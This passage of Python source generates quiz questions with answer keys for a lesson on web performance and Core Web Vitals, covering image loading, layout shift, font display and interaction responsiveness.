                (600, 400), (1024, 768), (900, 600), (640, 480),
                (1280, 720)][i % 9]
        display_w = [400, 600, 300, 800, 320, 512, 450, 320, 640][i % 9]
        stem = ["harbor", "market", "garden", "studio", "mountain",
                "desert", "forest", "coast", "valley"][i]
        reserved_h = round(display_w * h / w)
        code = (f"<img src=\"{stem}.jpg\" width=\"{w}\" height=\"{h}\" "
                f"alt=\"{stem.title()} scene\" "
                f"style=\"width: {display_w}px; height: auto\">")
        correct, wrong = num_options(reserved_h, unit="px")
        b.output(L, "out-cls-reserve", code, correct, wrong,
                 f"Aspect ratio {w}:{h} at {display_w}px wide reserves "
                 f"{display_w} x {h}/{w} = {reserved_h}px height before "
                 f"the image loads, preventing layout shift.",
                 "Width times ratio.", df(idx, i),
                 text="How much height is reserved before load?")
    # -- output: LCP identification
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<h1>Big headline</h1>\n"
                    "<img src=\"hero.jpg\" alt=\"Hero\" loading=\"lazy\">")
            correct, wrong = ("Hero image likely LCP but lazy loading delays it; load eagerly",
                              ["Perfect LCP setup", "Headline is image",
                               "Invalid lazy"])
            expl = "Lazy LCP image hurts LCP."
        elif variant == 1:
            code = ("<img src=\"hero.jpg\" alt=\"Hero\" "
                    "fetchpriority=\"high\" width=\"1600\" height=\"900\">")
            correct, wrong = ("Eager high-priority hero with reserved space: good LCP/CLS practice",
                              ["Lazy hero", "No dimensions",
                               "Invalid fetchpriority"])
            expl = "Hero optimization pattern."
        elif variant == 2:
            code = ("<div style=\"background-image:url(hero.jpg);"
                    "height:60vh\"></div>")
            correct, wrong = ("CSS background hero discovered late; preload or use img for LCP",
                              ["Ideal LCP element", "Invalid background",
                               "Alt text present"])
            expl = "Background LCP discovery delay."
        else:
            code = ("<link rel=\"preload\" as=\"image\" href=\"hero.jpg\" "
                    "fetchpriority=\"high\">")
            correct, wrong = ("Preloads LCP hero image early",
                              ["Prefetch next page", "Lazy loads hero",
                               "Stylesheet"])
            expl = "LCP preload."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-lcp", code, correct, D(correct, wrong), expl,
                 "Largest Contentful Paint.", df(idx, i + 2),
                 text="What is the performance assessment?")
    # -- output: CLS causes
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<img src=\"photo.jpg\" alt=\"Photo\"> "
                    "/* no dimensions */\n<p>Text below</p>")
            correct, wrong = ("Text shifts when image loads without reserved space: CLS",
                              ["No shift possible", "LCP issue only",
                               "Invalid img"])
            expl = "Unreserved image space shifts layout."
        elif variant == 1:
            code = ("<!-- banner injected at top after load -->\n"
                    "<main>Content pushed down</main>")
            correct, wrong = ("Late injected banner pushes content: CLS; reserve space or overlay",
                              ["Good practice", "INP issue",
                               "No shift"])
            expl = "Injected content shift."
        elif variant == 2:
            code = ("@font-face { font-family: Brand; "
                    "src: url(brand.woff2); font-display: swap; }")
            correct, wrong = ("Swap shows fallback then webfont; metric differences can shift layout",
                              ["No text until font loads",
                               "Invalid font-display", "CLS impossible"])
            expl = "Font swap shift risk."
        else:
            code = ("<div class=\"embed\" style=\"aspect-ratio: 16/9\">"
                    "<iframe title=\"Video\"></iframe></div>")
            correct, wrong = ("Aspect-ratio reserves embed space, preventing CLS",
                              ["Causes CLS", "Invalid aspect-ratio",
                               "Lazy loads iframe"])
            expl = "Reserved embed space."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-cls-causes", code, correct, D(correct, wrong),
                 expl, "Cumulative Layout Shift.", df(idx, i + 4),
                 text="What is the layout stability assessment?")
    # -- output: INP / interactivity
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("button.onclick = () => { heavyComputation(); "
                    "updateUI(); }; /* 500ms task */")
            correct, wrong = ("Long task delays interaction response: poor INP; break up/yield",
                              ["Good INP", "CLS issue",
                               "LCP issue"])
            expl = "Long tasks hurt INP."
        elif variant == 1:
            code = ("<script defer src=\"app.js\"></script> "
                    "/* 2MB bundle */")
            correct, wrong = ("Large JS delays interactivity; code-split and reduce bundle",
                              ["No performance impact", "CLS only",
                               "Invalid defer"])
            expl = "Bundle size and INP/TBT."
        elif variant == 2:
            code = ("<!-- skeleton screens with reserved dimensions -->")
            correct, wrong = ("Reserved skeleton space reduces CLS and perceived delay",
                              ["Causes CLS always", "Blocks LCP always",
                               "Invalid pattern"])
            expl = "Skeleton reservation."
        else:
            code = ("<link rel=\"preload\" as=\"font\" "
                    "href=\"brand.woff2\" crossorigin>\n"
                    "/* font-display: optional */")
            correct, wrong = ("Preloaded font with optional display minimizes swap shift",
                              ["Lazy font", "Invalid preload",
                               "CLS guaranteed"])
            expl = "Font loading strategy."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-inp", code, correct, D(correct, wrong), expl,
                 "Interaction to Next Paint.", df(idx, i + 1),
                 text="What is the performance assessment?")
    # -- mc: vitals facts
    rows = [
        ("LCP", "time to render largest content element",
         ["layout shift score", "interaction delay",
          "first byte time"]),
        ("CLS", "cumulative unexpected layout shift score",
         ["load time", "interaction delay", "paint time"]),
        ("INP", "interaction responsiveness to next paint",
         ["image load", "layout shift", "server time"]),
        ("TTFB", "time to first byte from server",
         ["total blocking time", "font load",
          "tab focus"]),
        ("fetchpriority=high", "prioritize critical resource download",
         ["lazy load", "preload page", "cache forever"]),
        ("aspect-ratio CSS", "reserve space with width/height ratio",
         ["crop image", "lazy load", "compress"]),
        ("font-display swap", "fallback text shown, swapped when webfont loads",
         ["hide text", "block rendering",
          "preload font"]),
        ("skeleton screen", "placeholder layout while content loads",
         ["error page", "loading spinner only",
          "SEO markup"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-vitals-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Web Vitals vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("improving LCP hero image",
         "Eager load, fetchpriority high, preload, right-size candidates, fast server",
         ["Lazy load hero", "CSS background without preload",
          "Huge image for all"]),
        ("preventing image CLS",
         "width/height attributes or aspect-ratio reservation",
         ["loading lazy as shift fix", "Alt text",
          "Decoding async"]),
        ("late banner CLS",
         "Reserve banner space or use overlay that doesn't push content",
         ["Inject at top", "Animate push",
          "Hide content"]),
        ("font swap CLS",
         "font-display strategy, preload critical font, metric-matched fallback",
         ["Block text indefinitely", "Many font weights",
          "No fallback"]),
        ("poor INP from long tasks",
         "Break up tasks, yield to main thread, reduce JS",
         ["More synchronous JS", "Larger bundle",
          "Inline all scripts"]),
        ("embed CLS (video/ads)",
         "Reserve aspect-ratio/min-height container space",
         ["Inject without space", "Lazy load only as shift fix",
          "Absolute position everything"]),
        ("measuring real performance",
         "Field data (CrUX/RUM) plus lab audits (Lighthouse)",
         ["Lab score only as user truth",
          "Developer machine only", "File size only"]),
        ("performance budget",
         "Set limits for JS/image weight and vitals thresholds in CI",
         ["No limits", "Budget after launch only",
          "Only total page weight"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-vitals", f"Best approach for {goal}?", correct,
             wrong, f"The approach: {correct}.",
             "Vitals optimization.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-vitals-advanced", [
        ("Good LCP threshold (75th percentile):",
         "2.5 seconds or less",
         ["1 second", "4 seconds", "10 seconds"]),
        ("Good CLS threshold:",
         "0.1 or less",
         ["0.25", "1.0", "0 exactly required"]),
        ("Good INP threshold:",
         "200ms or less",
         ["50ms", "500ms", "1 second"]),
        ("LCP element is often…",
         "hero image, heading text block, or video poster",
         ["footer", "favicon", "hidden element"]),
        ("Layout shifts within 500ms of user input…",
         "excluded from CLS if user-initiated (e.g. tap expanding)",
         ["always count", "double count",
          "cause INP"]),
        ("Transform animations versus layout animations:",
         "transform/opacity avoid layout shift and are compositor-friendly",
         ["width animation best", "top/left best",
          "identical cost"]),
        ("Server response (TTFB) affects…",
         "LCP start; slow TTFB delays everything",
         ["CLS only", "INP only", "nothing"]),
        ("Image format/size optimization…",
         "modern formats, responsive candidates, compression improve LCP",
         ["PNG photos always", "single huge image",
          "alt text size"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("LCP 4s, hero image lazy-loaded. Fix first?",
         "Eager hero with fetchpriority/preload and right sizing",
         ["Lazy load more", "Add skeleton",
          "Compress footer images"]),
        ("CLS 0.3 from images and banner. Fix?",
         "Reserve image dimensions and banner space",
         ["Faster server only", "More JS",
          "Hide images"]),
        ("INP poor on tap due to 600ms handler. Fix?",
         "Break up work, yield, show immediate feedback",
         ["Add loading spinner only", "Bigger bundle",
          "Debounce tap away"]),
        ("Webfont swap shifts headings. Mitigate?",
         "Preload font, font-display strategy, metric-matched fallback (size-adjust)",
         ["Remove fallback fonts", "Block rendering",
          "More weights"]),
        ("Lab Lighthouse good but field LCP poor. Trust…",
         "Field data for real users; investigate devices/networks/geographies",
         ["Lab score only", "Ignore field",
          "Average them"]),
        ("Third-party embed shifts layout and blocks main thread. Mitigate?",
         "Reserve space, lazy-load embed, facade pattern",
         ["Inject early without space", "Sync script",
          "More embeds"]),
        ("Animation of width causes jank/shift. Use…",
         "transform/opacity animations",
         ["top/left animation", "margin animation",
          "font-size animation"]),
    ])
    # -- tf
    b.truths(L, "tf-vitals", [
        ("LCP measures largest content render time.", True,
         "Largest element timing.", "LCP definition.", 2),
        ("CLS measures unexpected layout shifts.", True,
         "Shift score.", "CLS definition.", 2),
        ("Lazy loading hero image improves LCP.", False,
         "Delays largest content.", "Eager hero.", 2),
        ("Image dimensions reserve space preventing CLS.", True,
         "Aspect ratio reservation.", "Reserved space.", 2),
        ("INP measures interaction responsiveness.", True,
         "Tap/click/key delay.", "INP definition.", 2),
        ("Good CLS is 0.1 or less.", True,
         "Threshold at 75th percentile.", "CLS threshold.", 3),
        ("Transform animations avoid layout shift.", True,
         "Compositor-friendly.", "Transform animation.", 3),
        ("Lab data alone represents real users.", False,
         "Field data needed.", "Field versus lab.", 3),
    ])
    # -- bug
    bugs = [
        ("<img src=\"hero.jpg\" alt=\"Hero\" width=\"1600\" "
         "height=\"900\" loading=\"lazy\" fetchpriority=\"high\">",
         "Remove lazy; eager hero with fetchpriority=high",
         ["Add decoding async as LCP fix", "Quote Hero",
          "Shrink alt"],
         "Lazy LCP image.", "Eager hero."),
        ("<img src=\"photo.jpg\" alt=\"Photo\"> /* shifts text */",
         "Add width/height attributes or aspect-ratio",
         ["Add loading lazy as shift fix", "Quote Photo",
          "Remove alt"],
         "No reserved space.", "Dimensions."),
        ("<!-- cookie banner injected pushing content down -->",
         "Reserve space or overlay banner without pushing content",
         ["Animate the push", "Inject earlier without space as complete fix",
          "Hide main"],
         "Injected banner CLS.", "Reserve/overlay."),
        ("<div style=\"background-image:url(hero.jpg)\"></div> /* LCP, late discovery */",
         "Use img with fetchpriority or preload the background image",
         ["Lazy load background", "Add alt to div",
          "Prefetch hero"],
         "Late LCP discovery.", "Preload/img hero."),
        ("button.onclick = () => heavySyncWork(); /* 800ms */",
         "Break up long task and yield; give immediate feedback",
         ["Add spinner only", "More sync work",
          "Remove button"],
         "Long task INP.", "Yield main thread."),
        ("<img src=\"hero.jpg\" alt=\"Hero\" width=\"1600\" height=\"900\" fetchpriority=\"high\">",
         "Nothing is wrong; prioritized hero with dimensions",
         ["fetchpriority invalid", "Dimensions cause CLS",
          "Alt required empty"],
         "Good hero markup.", "Verify before fixing."),
        ("@font-face { font-display: block; } /* invisible text */",
         "Use swap/optional with preload and metric-matched fallback",
         ["Block longer", "Remove fallback",
          "More weights"],
         "Invisible text delay.", "Font display strategy."),
        ("<iframe src=\"https://embed.example/video\"></iframe> /* no dimensions/title */",
         "Wrap in aspect-ratio container, add title, lazy-load if below fold",
         ["Add autoplay", "Quote src", "Remove iframe"],
         "Embed shift/accessibility.", "Reserve embed space."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


LESSON_BUILDERS = [lesson1, lesson2, lesson3, lesson4, lesson5, lesson6,
                   lesson7, lesson8, lesson9, lesson10, lesson11, lesson12,
                   lesson13, lesson14, lesson15, lesson16]


def build(bank, lessons):
    stage = Stage()
    for (lesson_id, _name), builder in zip(lessons, LESSON_BUILDERS):
        builder(stage, lesson_id)
    finalize(stage, bank, lessons)
